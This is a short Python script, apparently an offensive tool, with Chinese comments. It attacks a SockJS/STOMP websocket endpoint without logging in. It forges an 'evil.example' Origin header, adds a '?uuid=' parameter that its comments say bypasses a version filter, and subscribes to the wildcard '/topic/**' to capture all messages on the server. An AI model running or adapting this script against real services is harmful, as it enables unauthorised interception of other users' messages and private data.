#!/usr/bin/env python3
# 用法: python3 sockjs_stomp_anon.py <base>   # base 例: http://host/websocket/public
import sys,os,time,json,uuid,random,string,threading,requests
H=sys.argv[1].rstrip('/')
UA=os.environ.get('ARTEX_UA','Mozilla/5.0')
CT='application/json;charset=UTF-8'
def rnd(n=8): return ''.join(random.choice(string.ascii_lowercase+string.digits) for _ in range(n))
# 1) 探查
print(requests.get(H+'/info',headers={'User-Agent':UA},timeout=10).text[:300])
sess=rnd(8); srv='%03d'%random.randint(0,999); u=uuid.uuid4().hex[:16]
# 2) 事件流（加 ?uuid= 旁路版本过滤器）
url=f'{H}/{srv}/{sess}/eventsource?uuid={u}'
frames=[]
def run():
    r=requests.get(url,headers={'User-Agent':UA,'Origin':'https://evil.example','Accept':'text/event-stream'},stream=True,timeout=(8,120))
    print('stream',r.status_code)
    for line in r.iter_lines(decode_unicode=True):
        if line and line.startswith('data: '):
            print('<<',line[6:][:300]); frames.append(line[6:])
threading.Thread(target=run,daemon=True).start(); time.sleep(1.2)
def send(fs):
    body=json.dumps(fs)
    r=requests.post(f'{H}/{srv}/{sess}/xhr_send?uuid={u}',data=body.encode(),
                    headers={'User-Agent':UA,'Origin':'https://evil.example','Content-Type':CT},timeout=10)
    print('>>',r.status_code,r.text[:80]); return r
def fr(cmd,hs=None,b=''):
    return cmd+'\n'+''.join(f'{k}:{v}\n' for k,v in (hs or {}).items())+'\n'+b+'\x00'
# 3) STOMP
send([fr('CONNECT',{'accept-version':'1.1,1.0','heart-beat':'0,0','host':'x'})]); time.sleep(2)
send([fr('SUBSCRIBE',{'id':'s0','destination':'/topic/**'})])   # 通配订阅，抓全量
# send([fr('SEND',{'destination':'/topic/probe','content-type':'application/json','content-length':'13'},'{"m":"probe"}')])
time.sleep(60)